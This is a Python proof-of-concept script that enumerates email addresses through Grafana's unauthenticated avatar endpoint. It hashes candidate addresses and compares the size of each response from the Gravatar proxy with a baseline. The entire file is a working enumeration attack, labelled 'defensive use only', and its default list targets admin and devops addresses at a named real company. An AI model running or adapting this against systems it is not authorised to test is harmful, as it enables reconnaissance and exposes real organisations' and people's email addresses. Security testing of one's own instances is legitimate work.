#!/usr/bin/env python3
"""
Grafana Avatar Endpoint - Email Enumeration via Gravatar Proxy
Endpoint: GET /avatar/:hash (Unauthenticated)

The avatar endpoint proxies to Gravatar using MD5(email).
Different response sizes indicate whether a Gravatar exists for that email.

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import hashlib
import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def enumerate_emails(base_url, email_list):
    """Check which emails have Gravatar profiles via Grafana avatar proxy"""
    print("=== Grafana Avatar Email Enumeration PoC ===\n")

    # First, get baseline (non-existent email)
    fake_hash = hashlib.md5(b"definitely-not-a-real-email@x9z8.invalid").hexdigest()
    baseline = requests.get(
        f"{base_url}/avatar/{fake_hash}",
        verify=False,
    )

    if baseline.status_code != 200:
        print(f"[-] Avatar endpoint not accessible: HTTP {baseline.status_code}")
        return

    baseline_size = len(baseline.content)
    print(f"[*] Baseline (no avatar): {baseline_size} bytes")
    print(f"[*] Testing {len(email_list)} emails...\n")

    found = []
    for email in email_list:
        email_clean = email.strip().lower()
        md5_hash = hashlib.md5(email_clean.encode()).hexdigest()

        r = requests.get(
            f"{base_url}/avatar/{md5_hash}",
            verify=False,
        )

        size = len(r.content)
        has_gravatar = size != baseline_size

        if has_gravatar:
            print(f"  [!] {email_clean} -> GRAVATAR FOUND ({size} bytes, hash: {md5_hash})")
            found.append(email_clean)
        else:
            print(f"  [ ] {email_clean} -> No gravatar ({size} bytes)")

    print(f"\n[*] Results: {len(found)}/{len(email_list)} emails have Gravatar profiles")
    if found:
        print(f"[*] Confirmed emails:")
        for e in found:
            print(f"    - {e}")

    return found


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 avatar_email_enum.py <grafana_url> [email_file]")
        print("  If no email file provided, uses default test list")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")

    if len(sys.argv) > 2:
        with open(sys.argv[2]) as f:
            emails = [line.strip() for line in f if line.strip()]
    else:
        # Default test emails
        emails = [
            "admin@t-systems.net",
            "admin@t-systems.com",
            "grafana@t-systems.net",
            "monitoring@t-systems.net",
            "devops@t-systems.net",
            "test@example.com",
        ]

    enumerate_emails(base_url, emails)


if __name__ == "__main__":
    main()
